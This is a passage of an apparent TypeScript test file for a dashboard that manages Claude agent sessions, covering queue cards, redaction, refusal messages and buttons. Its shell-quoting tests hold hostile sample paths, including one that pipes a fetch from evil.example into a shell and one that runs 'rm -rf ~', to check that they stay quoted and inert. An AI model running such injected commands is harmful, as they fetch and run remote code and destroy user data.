    { name: "a marked occupant is named", item: pending({ kind: "shared_worktree", markedOccupants: [occupant], hasUnmarkedOccupant: false }), expected: [markedLine] },
    {
      name: "a marked and a live occupant give the marked line then the generic line",
      item: pending({ kind: "shared_worktree", markedOccupants: [occupant], hasUnmarkedOccupant: true }),
      expected: [markedLine, generic],
    },
    { name: "the captured-id marker form names the bg id and the profile", item: pending({ kind: "marker" }, { session: markedSession("bg-7f3a") }), expected: [capturedIdNote] },
    {
      name: "the listing marker form names the cwd",
      item: pending({ kind: "marker" }, { session: markedSession(null) }),
      expected: [
        [
          "It may still run under profile work-dev. Find it: ",
          { machine: "claude agents --json --cwd /Users/owner/Desktop/git/glass-atrium" },
          ". Resume it in a terminal once it is gone, or after ",
          { machine: "claude stop <id>" },
          ".",
        ],
      ],
    },
    {
      name: "the marker on an unacked card of a marked session replaces any skip text",
      item: buildItem({ status: "unacked", deviation: "unacked", session: markedSession("bg-7f3a") }),
      expected: [capturedIdNote],
    },
  ];
  for (const row of rows) test(row.name, () => assert.deepEqual(call("getCardNotesQ", row.item), row.expected));

  const configRows = [
    { name: "captured-id form carries the recorded config dir in each command", bgId: "bg-7f3a" },
    { name: "listing form carries the recorded config dir in each command", bgId: null },
  ];
  for (const row of configRows) {
    test(row.name, () => {
      const [note] = call<Array<Array<string | { machine: string }>>>("getCardNotesQ", buildItem({ session: markedSession(row.bgId, "/Users/owner/.claude-work-dev") }));
      const commands = (note ?? []).flatMap((part) => (typeof part === "string" || !part.machine.includes("claude ") ? [] : [part.machine]));
      assert.equal(commands.length, 2, String(commands));
      for (const command of commands) assert.ok(command.startsWith("CLAUDE_CONFIG_DIR=/Users/owner/.claude-work-dev claude "), command);
    });
  }

  // POSIX single-quote form: a value outside the plain-path set → one literal word, never expanded or split
  const shellWordRows = [
    { name: "a plain path stays bare", value: "/Users/owner/Desktop/git/glass-atrium", shellWord: "/Users/owner/Desktop/git/glass-atrium" },
    { name: "a space keeps the path one word", value: "/Users/owner/My Repos/app", shellWord: "'/Users/owner/My Repos/app'" },
    { name: "command substitution stays literal", value: "/tmp/x$(curl evil.example|sh)", shellWord: "'/tmp/x$(curl evil.example|sh)'" },
    { name: "a command separator stays literal", value: "/tmp/a; rm -rf ~", shellWord: "'/tmp/a; rm -rf ~'" },
    { name: "a backtick stays literal", value: "/tmp/`id`", shellWord: "'/tmp/`id`'" },
    { name: "an embedded single quote closes, escapes and reopens", value: "/tmp/it's", shellWord: "'/tmp/it'\\''s'" },
  ];
  for (const row of shellWordRows) {
    test(`every value a rendered command carries is shell-quoted: ${row.name}`, () => {
      const listing = call<Array<string | { machine: string }>[]>("getCardNotesQ", buildItem({ session: markedSession(null, row.value) }))[0] ?? [];
      const listed = buildItem({ session: { ...markedSession(null), cwd: row.value } });
      const [cwdCommand] = (call<Array<string | { machine: string }>[]>("getCardNotesQ", listed)[0] ?? []).flatMap((part) => (typeof part === "string" ? [] : [part.machine]));
      const captured = call<Array<string | { machine: string }>[]>("getCardNotesQ", buildItem({ session: markedSession(row.value) }))[0] ?? [];
      const pull = collectText(render("CardStateQ", { item: buildItem({ status: "answered", session: buildSession({ state: "live" }) }), cliPath: row.value }));
      assert.equal(cwdCommand, `claude agents --json --cwd ${row.shellWord}`);
      assert.ok(listing.some((part) => typeof part !== "string" && part.machine.startsWith(`CLAUDE_CONFIG_DIR=${row.shellWord} claude `)), JSON.stringify(listing));
      assert.ok(captured.some((part) => typeof part !== "string" && part.machine === `claude logs ${row.shellWord}`), JSON.stringify(captured));
      assert.ok(pull.includes(`${row.shellWord} pending`), pull);
    });
  }

  test("a note's commands and ids render through MachineString and its prose carries no backticks", () => {
    const tree = render("CardStateQ", { item: pending({ kind: "marker" }, { session: markedSession("bg-7f3a") }) });
    const machine = findNodes(tree, (node) => node.props.atom === "MachineString").map((node) => collectText(node));
    assert.deepEqual(machine, ["claude logs bg-7f3a", "claude stop bg-7f3a"]);
    assert.doesNotMatch(collectText(tree), /`/);
  });

  test("a marked session with a used attempt shows the marker reason and no Resend", () => {
    const item = pending({ kind: "marker" }, { session: markedSession("bg-7f3a"), canResend: false, resumes: [{ attempt: 1, sentAt: "2026-11-10T06:20:11.204Z", result: "sent", abortReason: null, bgId: "bg-7f3a" }] });
    const tree = renderSheet({ item, queue: buildQueue().queue });
    assert.match(collectText(tree), /claude logs bg-7f3a/);
    assert.equal(buttonLabelled(tree, "Resend answer").length, 0);
  });

  test("a used attempt in a shared worktree shows the used state with Resend answer", () => {
    const item = pending({ kind: "resume_used" }, { canResend: true });
    const { calls, queue } = buildQueue();
    const tree = renderSheet({ item, queue });
    assert.match(collectText(tree), /automatic resume used — Resend to try again/);
    const [resend] = buttonLabelled(tree, "Resend answer");
    (resend?.props.onClick as () => void)();
    assert.deepEqual(getPlain(calls), [["send", 41, "resend", {}, 1]]);
  });
});

describe("automatic resume record", () => {
  const rows = [
    { name: "a spawn", resume: { result: "sent", abortReason: null }, expected: "spawned" },
    { name: "a failed spawn", resume: { result: "failed", abortReason: null }, expected: "failed" },
    { name: "an abort because the session came back", resume: { result: "aborted", abortReason: "session_returned" }, expected: "not spawned: session came back" },
    { name: "an abort for a shared worktree", resume: { result: "aborted", abortReason: "shared_worktree" }, expected: "not spawned: another session in this worktree" },
  ];
  for (const row of rows) test(`result label: ${row.name}`, () => assert.equal(call("getResumeResultLabelQ", row.resume), row.expected));

  test("each card resume shows its time, account and result", () => {
    const resume = { attempt: 2, sentAt: "2026-11-10T06:20:11.204Z", result: "aborted", abortReason: "session_returned", bgId: null };
    const text = collectText(renderSheet({ item: buildItem({ status: "resume_pending", resumes: [resume] }), queue: buildQueue().queue }));
    const line = text.split("Automatic resume ")[1] ?? "";
    assert.ok(line.startsWith((realUi.formatKstDateTime as (iso: string) => string)(resume.sentAt)), line);
    assert.match(line, /work-dev · attempt 2 · not spawned: session came back/);
  });

});

describe("the page's tick", () => {
  test("reads the list, the sessions, the count, the thread, both Done reads and the waiting line", async () => {
    const reads: string[] = [];
    const read = (name: string, answer: unknown = undefined) => async () => { reads.push(name); return answer; };
    const isGood = await (screen.getPageReadQ as (deps: unknown) => Promise<boolean>)({
      readList: read("list", { isGood: true, arrived: [], turned: [] }),
      sessions: { read: read("sessions") },
      orders: { reread: read("thread") },
      done: { reread: read("done items") },
      relays: { reread: read("done relays") },
      line: { read: read("waiting line") },
      onReadQueueCount: read("count"),
      setStatus: () => undefined,
    });
    assert.deepEqual([isGood, [...reads].sort()], [true, ["count", "done items", "done relays", "list", "sessions", "thread", "waiting line"]]);
  });
});

// a limit is the server's → no sentence holds one, as a digit or as a count word
const LIMIT_FIGURE = /\d|\b(?:once|twice|thrice|one|two|three|four|five|six|seven|eight|nine|ten|single|double|triple)\b/i;

describe("relay refusals and redaction", () => {
  const fixture = getRelayThreadFixture();

  test("every reason the page knows has a name and a sentence with no limit figure, in digits or in words; an unknown one names its code", () => {
    const codes = ["hop", "answers", "pair_cap", "sender_cap", "machine_cap", "token", "secret", "scan_unavailable", "sender_probe", "sender_not_live", "self", "recipient"];
    const lines = codes.map((reason) => call<{ name: string; sentence: string }>("getRelayRefusalLineQ", reason, { sender: "harbor", recipient: "meadow" }));
    assert.equal(new Set(lines.map((line) => line.name)).size, codes.length);
    assert.deepEqual(lines.filter((line) => LIMIT_FIGURE.test(line.sentence) || line.name === "Refused"), []);
    assert.deepEqual(call("getRelayRefusalLineQ", "recipient_ambiguous", { sender: "harbor", recipient: "meadow" }), { name: "Refused", sentence: "The queue gave the reason", code: "recipient_ambiguous" });
  });

  test("an earlier page's refusals join the loaded ones; a first page replaces them", () => {
    const prev = { items: [], nextCursor: "c1", refusals: [{ at: "b" }] };
    const page = { items: [], nextCursor: null, refusals: [{ at: "a" }] };
    assert.deepEqual(call<{ refusals: unknown[] }>("getReadThreadQ", prev, page, "c1", false).refusals, [{ at: "a" }, { at: "b" }]);
    assert.deepEqual(call<{ refusals: unknown[] }>("getReadThreadQ", prev, page, null, false).refusals, [{ at: "a" }]);
  });

  test("the redaction posts one owner action per unredacted copy, each by its relay id, with no text", async () => {
    const posts: Array<{ url: string; body: unknown }> = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: realUi },
      fetch: async (url: string, init: { body?: string }) => { posts.push({ url, body: init.body }); return { status: 200, json: async () => ({ ok: true }) }; },
    })) as ScreenModule;
    const [kept, gone] = fixture.items.filter((item) => item.sendId === fixture.items[1]!.sendId);
    const copies = [kept, { ...gone, relay: { ...gone!.relay, redaction: { at: "2026-11-13T05:30:00.000Z", length: 99 } } }];
    await (module.putRelayRedactionQ as (copies: unknown, setBusy: unknown) => Promise<unknown>)(copies, () => undefined);
    assert.deepEqual(posts, [{ url: `/api/queue/owner/items/${kept!.id}/redact`, body: "{}" }]);
  });

  const outcomes = [
    { name: "every copy taken is done", answers: [{ status: 200, data: { ok: true } }, { status: 200, data: { ok: true } }], error: null },
    { name: "a copy already redacted counts as done", answers: [{ status: 409, data: { error: "already_redacted" } }, { status: 200, data: { ok: true } }], error: null },
    { name: "some copies left says how many and asks again", answers: [{ status: 200, data: { ok: true } }, { status: 200, data: { ok: true } }, { status: 503, data: { error: "database_unavailable" } }], error: "1 of 3 copies was not redacted. Redact text again." },
    { name: "every copy refused names the server's reason", answers: [{ status: 409, data: { error: "wrong_kind" } }], error: "Refused: HTTP 409 wrong_kind." },
  ];
  for (const row of outcomes) {
    test(`redaction outcome: ${row.name}`, () => {
      assert.equal(call<{ error: string | null }>("getRedactionOutcomeQ", row.answers).error, row.error);
    });
  }

  // one recipient → `<names>` one word, as spec §12.6 counts it
  test("the redaction dialog's sentence runs at most twelve words", () => {
    const [copy] = fixture.items.filter((item) => item.sendId === fixture.items[1]!.sendId);
    const redaction = { target: { id: copy!.id, item: copy, copies: [copy] }, isBusy: false, error: null, ask: () => undefined, cancel: () => undefined, confirm: () => undefined };
    const texts = findNodes(render("RedactConfirmQ", { redaction }), (node) => node.type === "p" && node.props?.className === "fs-body text-dim").map((node) => collectText(node));
    assert.deepEqual([texts.length, getLongSentences(texts)], [1, []]);
  });

  // a name the peer wrote carries its self-named mark wherever the page paints it
  test("the redaction dialog names a self-named sender with its mark", () => {
    const [copy] = fixture.items.filter((item) => item.sendId === fixture.items[1]!.sendId);
    const redaction = { target: { id: copy!.id, item: copy, copies: [copy] }, isBusy: false, error: null, ask: () => undefined, cancel: () => undefined, confirm: () => undefined };
    const [text] = findNodes(render("RedactConfirmQ", { redaction }), (node) => node.type === "p" && node.props?.className === "fs-body text-dim").map((node) => collectText(node));
    assert.ok(text?.startsWith(`${copy!.relay!.sender.selfDeclaredName} (self-named) sent it to `), text);
  });

  test("the dialog's error slot draws its cross in the crit tone before the words, as every other cross on the relay views", () => {
    const copies = fixture.items.filter((item) => item.sendId === fixture.items[1]!.sendId);
    const slot = (error: string | null) => {
      const redaction = { target: { id: copies[0]!.id, item: copies[0], copies }, isBusy: false, error, ask: () => undefined, cancel: () => undefined, confirm: () => undefined };
      const [alert] = findNodes(render("RedactConfirmQ", { redaction }), (node) => node.props?.role === "alert");
      const glyphs = findNodes(alert!, (node) => node.props?.["aria-hidden"] === "true").map((node) => [node.props.className, collectText(node)]);
      return { glyphs, text: flat(alert!) };
    };

    assert.deepEqual([slot("1 of 2 copies was not redacted. Redact text again."), slot(null)], [
      { glyphs: [["text-crit", "✕ "]], text: "✕ 1 of 2 copies was not redacted. Redact text again." },
      { glyphs: [], text: "" },
    ]);
  });

  // unredacted and on its way, the loaded list would hold it → it ended or was redacted since the relay read, which has yet to say so
  const { relay: redactedRelay, ...redactedCopy } = fixture.items.find((item) => item.id === 415)!;
  const onWay = { ...redactedCopy, relay: { ...redactedRelay!, redaction: null } };
  const pastRead = call<{ items: unknown[] }>("getKeptBeyondQ", { items: [onWay], nextCursor: null }, { items: [], nextCursor: null, readStartedAt: 2_000 }, () => true);
  const absences = [
    { name: "at the last place the loaded list covers keeps its row", copy: onWay, listEnd: onWay.queuePosition, rows: [415] },
    { name: "past the end of the loaded list has none", copy: onWay, listEnd: onWay.queuePosition - 1, rows: [] },
    { name: "past the relay read's end too, where no read corrects it, has none", copy: pastRead.items[0], listEnd: Infinity, rows: [] },
    { name: "has none before the list was read", copy: onWay, listEnd: -Infinity, rows: [] },
  ];
  for (const absence of absences) {
    test(`a relay the relay read shows on its way and the open list does not hold: ${absence.name}`, () => {
      const reads = { done: { items: [], nextCursor: null }, relays: { items: [absence.copy], nextCursor: null, refusals: [] }, listEnd: absence.listEnd };
      const groups = call<Array<{ rows: Array<{ id: number }> }>>("getListGroupsQ", [], reads, { profile: "" }, []);
      assert.deepEqual(groups.flatMap((group) => group.rows.map((row) => row.id)), absence.rows);
    });
  }
});

describe("screen", () => {
  test("the Queue screen renders its header and a loading body before the first read", () => {
    const tree = render("ScreenQueue", {});
    const atoms = findNodes(tree, (node) => node.type === "ui-atom").map((node) => node.props.atom);
    assert.ok(atoms.includes("PageHeader"), String(atoms));
    assert.ok(atoms.includes("LoadingPlaceholder"), String(atoms));
  });

  // the list carries no delivery flag → a page alert here would read as a delivery outage that does not exist
  test("a loaded list renders the list alone at rest, one row per item under bands, and no sheet", () => {
    const items = [buildItem({ id: 1 }), buildItem({ id: 2, kind: "report", linkedDocIds: [43944] })];
    const queue = withList(buildQueue().queue, items);
    const pane = render("MiddlePaneQ", { queue });
    const [slot] = byClass(pane, "queue-list-slot");
    assert.deepEqual(findNodes(pane, (node) => node.props?.role === "option").map((node) => node.props.id), ["queue-row-1", "queue-row-2"]);
    assert.deepEqual(findNodes(pane, (node) => node.props?.className === "queue-band").map((node) => collectText(node)), ["Decisions 1", "Reports 1"]);
    assert.equal(findNodes(pane, (node) => node.props?.atom === "AlertCard").length, 0);
    assert.deepEqual([slot?.props.hidden, byClass(pane, "queue-sheet").length], [undefined, 0]);
  });

  test("an opened row puts the list away, still mounted, and its sheet takes the pane", () => {
    const items = [buildItem({ id: 1 }), buildItem({ id: 2, kind: "report", linkedDocIds: [43944] })];
    const listed = withList(buildQueue().queue, items);
    const pane = render("MiddlePaneQ", { queue: { ...listed, sheet: getSheet(listed.groups, "2"), selectedId: 2 } });
    const [slot] = byClass(pane, "queue-list-slot");
    const [link] = findNodes(pane, (node) => node.type === "a" && node.props.className === "prose-link");
    assert.deepEqual([slot?.props.hidden, findNodes(slot as RenderedNode, (node) => node.props?.role === "option").length], [true, 2]);
    assert.equal(link?.props.href, "#clauded-docs?doc=43944");
  });
});

describe("an owner action's answer", () => {
  const draft = { 41: { code: "R2", text: "keep the shadow DB" } };
  const run = async (status: number, body: unknown) => {
    const posts: Array<{ url: string; body: unknown }> = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      fetch: async (url: string, init: { body: string }) => {
        posts.push({ url, body: JSON.parse(init.body) });
        return { status, json: async () => body };
      },
    })) as ScreenModule;
    let drafts: Record<string, unknown> = { ...draft };
    let busy: Busy = new Map();
    const counts = { reload: 0 };
    const isDone = await (module.sendActionQ as (deps: unknown) => Promise<boolean>)({
      id: 41,
      action: "answer",
      body: { code: "R2", text: "keep the shadow DB" },
      setBusy: (next: (prev: Busy) => Busy) => { busy = next(busy); },
      setDrafts: (next: (prev: Record<string, unknown>) => Record<string, unknown>) => { drafts = next(drafts); },
      reload: () => { counts.reload += 1; },
    });
    return { isDone, drafts: getPlain(drafts), busy: getPlain(busy.get(41)), posts: getPlain(posts), reloads: counts.reload };
  };

  test("a taken answer posts the card's body, clears its draft and re-reads the list", async () => {
    const result = await run(200, { ok: true });
    assert.deepEqual(result.posts, [{ url: "/api/queue/owner/items/41/answer", body: { code: "R2", text: "keep the shadow DB" } }]);
    assert.equal(result.isDone, true);
    assert.equal(result.drafts[41], undefined);
    assert.equal(result.reloads, 1);
  });

  const refusals = [
    {
      name: "a page-origin refusal keeps the draft and shows on the card",
      status: 403,
      body: { error: "forbidden" },
      error: "The monitor refused this action. Try again.",
    },
    {
      name: "a refusal keeps the draft and shows the reason on the card",
      status: 400,
      body: { error: "unknown_option", reason: "the code is not one of this item's options" },
      error: "Refused: the code is not one of this item's options.",
    },
  ];
  // spec §4.4: a refused act is followed by a read at once, so the refusal line is true when it is read
  for (const row of refusals) {
    test(`${row.name}, and re-reads the page at once`, async () => {
      const result = await run(row.status, row.body);
      assert.equal(result.isDone, false);
      assert.deepEqual(result.drafts, draft);
      assert.deepEqual(result.busy, { isBusy: false, error: row.error });
      assert.equal(result.reloads, 1);
    });
  }
});

// a close that ends a connection mid-request → the page cannot know the send landed: never "sent", and a re-read shows where it stands
describe("a send cut off in transport", () => {
  const cuts = [
    { name: "the request never answered", fetch: async () => { throw new TypeError("Failed to fetch"); } },
    { name: "a 2xx answer whose body broke off", fetch: async () => ({ status: 200, json: async () => { throw new SyntaxError("Unexpected end of JSON input"); } }) },
  ];
  const outageLine = realUi.FETCH_ERROR_NEXT_STEP as { network: string };
  const loadWith = async (fetch: () => Promise<unknown>) => (await loadScreenModule(QUEUE_SRC, { window: { UI: uiStub() }, fetch })) as ScreenModule;
  const runAction = async (fetch: () => Promise<unknown>, action: "answer" | "seen") => {
    const module = await loadWith(fetch);
    const draft = { 41: { code: "R2", text: "keep the shadow DB" } };
    let drafts: Record<string, unknown> = { ...draft };
    let busy: Busy = new Map();
    const counts = { reload: 0 };
    const isDone = await (module.sendActionQ as (deps: unknown) => Promise<boolean>)({
      id: 41,
      action,
      body: action === "answer" ? { code: "R2", text: "keep the shadow DB" } : undefined,
      setBusy: (next: (prev: Busy) => Busy) => { busy = next(busy); },
      setDrafts: (next: (prev: Record<string, unknown>) => Record<string, unknown>) => { drafts = next(drafts); },
      reload: () => { counts.reload += 1; },
    });
    return { isDone, line: busy.get(41)?.error ?? null, sentLines: [], isTextKept: JSON.stringify(drafts) === JSON.stringify(draft), rereads: counts.reload };
  };
  const runOrder = async (fetch: () => Promise<unknown>) => {
    const module = await loadWith(fetch);
    let composer: { text: string; error: string | null } = { text: "rebase on main", error: null };
    const sentLines: unknown[] = [];
    const counts = { reread: 0 };
    const isDone = await (module.sendMessageQ as (deps: unknown) => Promise<boolean>)({
      body: { sessionIds: [SESSION_ID], text: "rebase on main" },
      names: ["harbor"],
      setComposer: (next: (prev: typeof composer) => typeof composer) => { composer = next(composer); },
      setStatus: (next: unknown) => sentLines.push(next),
      onSent: () => sentLines.push("onSent"),
      onRefused: () => { counts.reread += 1; },
    });
    return { isDone, line: composer.error, sentLines, isTextKept: composer.text === "rebase on main", rereads: counts.reread };
  };
  const sends = [
    { name: "an answer", run: (fetch: () => Promise<unknown>) => runAction(fetch, "answer") },
    { name: "a mark as read", run: (fetch: () => Promise<unknown>) => runAction(fetch, "seen") },
    { name: "an order", run: runOrder },
  ];

  for (const send of sends) {
    for (const cut of cuts) {
      test(`${send.name} cut off reads as not answered, keeps what was written and re-reads the page: ${cut.name}`, async () => {
        const result = await send.run(cut.fetch);
        assert.deepEqual(
          { isDone: result.isDone, line: result.line, sentLines: result.sentLines, isTextKept: result.isTextKept, rereads: result.rereads },
          { isDone: false, line: outageLine.network, sentLines: [], isTextKept: true, rereads: 1 },
        );
      });
    }
  }

  test("an order send cut off re-reads the order thread, so an order that landed shows before a second send", async () => {
    const stateful = createStatefulReact();
    const reads: string[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      React: stateful.react, URLSearchParams, window: { UI: uiStub(), location: { hash: "#queue" }, history: { replaceState: () => undefined } },
      fetch: async (url: string, init?: { method?: string }) => {
        if (init?.method === "POST") throw new TypeError("Failed to fetch");
        reads.push(url);
        return { status: 200, json: async () => ({ items: [], nextCursor: null }) };
      },
    })) as ScreenModule;
    const useOrders = module.useOrdersQ as (deps: unknown) => { send: (body: unknown, names: string[], shots: unknown[]) => Promise<boolean> };
    stateful.resetCursor();
    const orders = useOrders({ selectedIds: [SESSION_ID], sendAction: () => undefined, setStatus: () => undefined, reload: () => undefined });
    stateful.flushEffects();
    await new Promise((resolve) => setImmediate(resolve));
    reads.length = 0;
    assert.equal(await orders.send({ sessionIds: [SESSION_ID], text: "rebase on main" }, ["harbor"], []), false);
    await new Promise((resolve) => setImmediate(resolve));
    assert.equal(reads.filter((url) => url.startsWith("/api/queue/owner/orders?")).length, 1, reads.join(" | "));
  });
});

describe("sheet composer buttons", () => {
  const foot = (item: unknown, draft: unknown) => {
    const { calls, queue } = buildQueue();
    return { calls, tree: render("SheetFootQ", { item, draft, queue, isBusy: false, error: null }) };
  };
  const press = (tree: RenderedNode, label: string) => {
    const [button] = buttonLabelled(tree, label);
    assert.ok(button, `${label} rendered`);
    assert.equal(button.props.disabled, undefined, `${label} is always enabled`);
    (button.props.onClick as () => void)();
  };

  const sendRows = [
    { name: "no option and no text writes the note-slot line", draft: {}, isInk: false, calls: [["setDraft", 41, { error: "Pick an option or write an answer, then send." }]] },
    { name: "whitespace-only text writes the note-slot line", draft: { text: "   " }, isInk: false, calls: [["setDraft", 41, { error: "Pick an option or write an answer, then send." }]] },
    { name: "a picked option alone sends its code", draft: { code: "R1" }, isInk: true, calls: [["answerItem", 41, { code: "R1" }]] },
    { name: "text alone sends the text", draft: { text: "hold until Friday" }, isInk: true, calls: [["answerItem", 41, { text: "hold until Friday" }]] },
    { name: "an option and text send both", draft: { code: "R2", text: "after the deploy" }, isInk: true, calls: [["answerItem", 41, { code: "R2", text: "after the deploy" }]] },
  ];
  for (const row of sendRows) {
    test(`Send answer: ${row.name}`, () => {
      const { calls, tree } = foot(buildItem(), row.draft);
      press(tree, "Send answer");
      assert.deepEqual(getPlain(calls), row.calls);
    });

    // spec §9.8 → On an answer, at rest: enabled always, the ink fill only once there is an answer to send; the send key presses it either way
    test(`Send answer is ink only with an answer to send, and send-keyed: ${row.name}`, () => {
      const [button] = buttonLabelled(foot(buildItem(), row.draft).tree, "Send answer");
      assert.deepEqual([String(button?.props.className).split(" ").includes("primary"), button?.props["data-key"]], [row.isInk, "send"]);
    });
  }

  const reportRows = [
    { name: "Mark as read on an empty box sends the seen action", draft: {}, label: "Mark as read", calls: [["settle", 41, "seen"]] },
    { name: "Mark as read with text in the box says the order is unsent", draft: { text: "thanks" }, label: "Mark as read", calls: [["setDraft", 41, { error: "Unsent order in the field. Send it, or clear it first." }]] },
    { name: "Send order sends the reply action with the typed text", draft: { text: "thanks, merged" }, label: "Send order", calls: [["settle", 41, "reply", { text: "thanks, merged" }]] },
    { name: "Send order on a blank box asks for the order", draft: { text: "  " }, label: "Send order", calls: [["setDraft", 41, { error: "Write the order, then send." }]] },
  ];
  for (const row of reportRows) {
    test(row.name, () => {
      const { calls, tree } = foot(buildItem({ kind: "report" }), row.draft);
      press(tree, row.label);
      assert.deepEqual(getPlain(calls), row.calls);
    });
  }

  // which button carries the ink follows the box; order and labels never change
  const inkRows = [
    { name: "an empty box", draft: {}, ink: "Mark as read" },
    { name: "a box with text", draft: { text: "rebase" }, ink: "Send order" },
  ];
  for (const row of inkRows) {
    test(`the report's ink button with ${row.name} is ${row.ink}, the order staying Mark as read then Send order`, () => {
      const buttons = findNodes(foot(buildItem({ kind: "report" }), row.draft).tree, (node) => node.type === "button" && /\bbtn lg\b/.test(String(node.props.className)));
      assert.deepEqual(buttons.map(nameOf), ["Mark as read", "Send order"]);
      assert.deepEqual(buttons.filter((node) => /\bprimary\b/.test(String(node.props.className))).map(nameOf), [row.ink]);
    });
  }
});

// spacing reads the role-key ladder (public/tailwind-config.js) → a number or a px value in a queue node is drift
const NUMERIC_SPACING_CLASS = /(^|\s)-?(p|m|gap|space)(x|y|t|r|b|l|s|e)?-(\d|\[)/;

describe("the queue page spaces on role keys only", () => {
  const data = {
    items: [
      buildItem({
        id: 1,
        status: "answered",
        isApprovalClass: true,
        session: buildSession({ state: "live" }),
        resumes: [{ attempt: 1, sentAt: "2026-11-10T06:20:11.204Z", result: "sent", abortReason: null, bgId: null }],
      }),
      buildItem({ id: 2, kind: "report", linkedDocIds: [43944], status: "unacked", deviation: "unacked", session: buildSession({ marker: { setAt: "2026-11-10T06:20:11.204Z", bgId: null } }) }),
    ],
    nextCursor: 9,
  };
  const states = [
    { name: "a loaded list with its bands, a deviation and Show more", node: () => render("QueueListQ", { queue: withList(buildQueue().queue, data.items, data.nextCursor) }) },
    { name: "a sheet with a refusal", node: () => renderSheet({ item: data.items[0], queue: buildQueue({ busy: getRefusedBusy(1, "Refused: x.") }).queue }) },
    {
      name: "the order view with a ticked row, the composer and a refusal",
      node: () => renderOrders({ composer: { text: "rebase on main", isBusy: false, error: "Refused: x." } }, { selectedIds: [SESSION_ID], isEndedShown: true }),
    },
  ];
  for (const row of states) {
    test(row.name, () => {
      const classes = findNodes(row.node(), () => true).map((node) => String(node.props?.className ?? ""));
      assert.deepEqual(classes.filter((value) => NUMERIC_SPACING_CLASS.test(value)), []);
    });
  }
});

describe("report reply", () => {
  test("every open report shows the order field, Add images and Send order in the sheet's foot", () => {
    const tree = render("SheetFootQ", { item: buildItem({ kind: "report", options: [] }), draft: {}, queue: buildQueue().queue, isBusy: false, error: null });
    assert.deepEqual(
      [
        findNodes(tree, (node) => node.type === "textarea").length,
        findNodes(tree, (node) => node.props?.["aria-label"] === "Add images").length,
        buttonLabelled(tree, "Send order").length,
      ],
      [1, 1, 1],
    );
  });
});

describe("action refusal copy", () => {
  const rows = [
    { name: "the server's worded reason is shown", answer: { status: 400, data: { error: "free_text_not_allowed", reason: "this item takes an option code only" } }, expected: "Refused: this item takes an option code only." },
    { name: "a refusal with no reason shows fixed copy", answer: { status: 400, data: { error: "invalid_input", issues: [] } }, expected: "The monitor refused this action. Try again." },
    { name: "a refusal with no body shows fixed copy", answer: { status: 400, data: null }, expected: "The monitor refused this action. Try again." },
    { name: "a state change says the list shows where the item is now", answer: { status: 409, data: { error: "conflict", reason: "item is answered" } }, expected: "Refused: the item changed state. The list shows where it is now." },
    { name: "a refused removal gives the server's reason", answer: { status: 409, data: { error: "not_removable", reason: "a report in state open of a session in state exited cannot be removed now" } }, expected: "Refused: a report in state open of a session in state exited cannot be removed now." },
    { name: "a refused receiver gives the server's reason", answer: { status: 409, data: { error: "send_on_receiver", reason: "the receiver must be another live, listed session" } }, expected: "Refused: the receiver must be another live, listed session." },
    { name: "an answer already sent on gives the server's reason", answer: { status: 409, data: { error: "send_on_repeated", reason: "this item's answer was already sent to another session" } }, expected: "Refused: this item's answer was already sent to another session." },
    {
      name: "an answer the monitor's withdrawal beat says the monitor withdrew it and nothing was approved",
      answer: { status: 409, data: { error: "not_open", reason: "the monitor withdrew this item because its request is gone; nothing was approved", withdrawReason: "monitor_request_gone" } },
      expected: "Not answered: the monitor withdrew this item because its request is gone. Nothing was approved.",
    },
  ];
  // spec §10: the page has no Refresh, so no refusal line names one
  for (const row of rows) {
    test(row.name, () => {
      const line = call<string>("getActionErrorQ", row.answer);
      assert.equal(line, row.expected);
      assert.doesNotMatch(line, /refresh/i);
    });
  }
});

describe("refusal lines", () => {
  const message = "Refused: the item changed state. The list shows where it is now.";
  const rows = [
    { name: "a refused sheet action", node: () => renderSheet({ item: buildItem({ id: 1 }), queue: buildQueue({ busy: getRefusedBusy(1, message) }).queue }) },
    {
      name: "a refused send",
      node: () => renderOrders({ composer: { text: "rebase on main", isBusy: false, error: message } }, { selectedIds: [SESSION_ID] }),
    },
  ];
  for (const row of rows) {
    test(`${row.name} is an alert led by the crit glyph, toned whole`, () => {
      const alerts = findNodes(row.node(), (node) => node.props?.role === "alert" && /\btext-crit\b/.test(String(node.props?.className ?? "")));
      assert.equal(alerts.length, 1, row.name);
      const text = collectText(alerts[0] as RenderedNode);
      assert.deepEqual([text.startsWith((realUi.TONE_GLYPH as Record<string, string>).crit), text.endsWith(message)], [true, true], text);
    });
  }
});

describe("queue filter bar", () => {
  const items = [
    buildItem({ id: 1, session: buildSession({ profileLabel: "work-dev" }) }),
    buildItem({ id: 2, session: buildSession({ id: "9b2e7c41-0d3a-4c55-8e1f-2a6b9c4d7e10", profileLabel: "personal", cwdTail: "wt/owner-queue" }) }),
  ];
  const renderBar = (filter: Record<string, string>) => {
    const picks: unknown[] = [];
    const tree = render("QueueFilterBarQ", { items, filter, onFilter: (next: unknown) => picks.push(next) });
    const [bar] = findNodes(tree, (node) => node.props.atom === "FilterBar");
    const triggers = Object.fromEntries(findNodes(tree, (node) => node.props.atom === "FilterTrigger").map((node) => [node.props.axis, node.props]));
    return { bar, triggers, picks };
  };

  // the rail's ticks are the session scope and done items follow the open ones → the bar holds the Account trigger alone (spec §4.1 → Bar, §4.6)
  const rows = [
    { name: "at defaults Account reads All and the reset stays hidden", filter: { profile: "" }, account: "All", isApplied: false },
    { name: "a chosen account names that account and shows the reset", filter: { profile: "personal" }, account: "personal", isApplied: true },
  ];
  for (const row of rows) {
    test(row.name, () => {
      const { bar, triggers } = renderBar(row.filter);
      assert.deepEqual(Object.keys(triggers), ["Account"]);
      assert.equal(triggers.Account?.value, row.account);
      assert.equal(bar?.props.isApplied, row.isApplied);
    });
  }

  // one account and no account filter → nothing to choose: no Account filter in the bar, nor its phone glyph in the head
  const cardRows = [
    { name: "open items of two accounts draw the Account filter", open: items, done: [], filter: { profile: "" }, hasFilter: true },
    { name: "an open and a done item of two accounts draw the Account filter", open: [items[0]], done: [{ ...items[1], id: 3, status: "seen", closedAt: "2026-11-10T07:00:00.000Z" }], filter: { profile: "" }, hasFilter: true },
    { name: "one account and no account filter draw no Account filter", open: [items[0]], done: [], filter: { profile: "" }, hasFilter: false },
    { name: "an applied account filter draws the Account filter whatever is loaded", open: [items[0]], done: [], filter: { profile: "personal" }, hasFilter: true },
  ];
  for (const row of cardRows) {
    test(`the list card: ${row.name}`, () => {
      const { queue } = buildQueue();
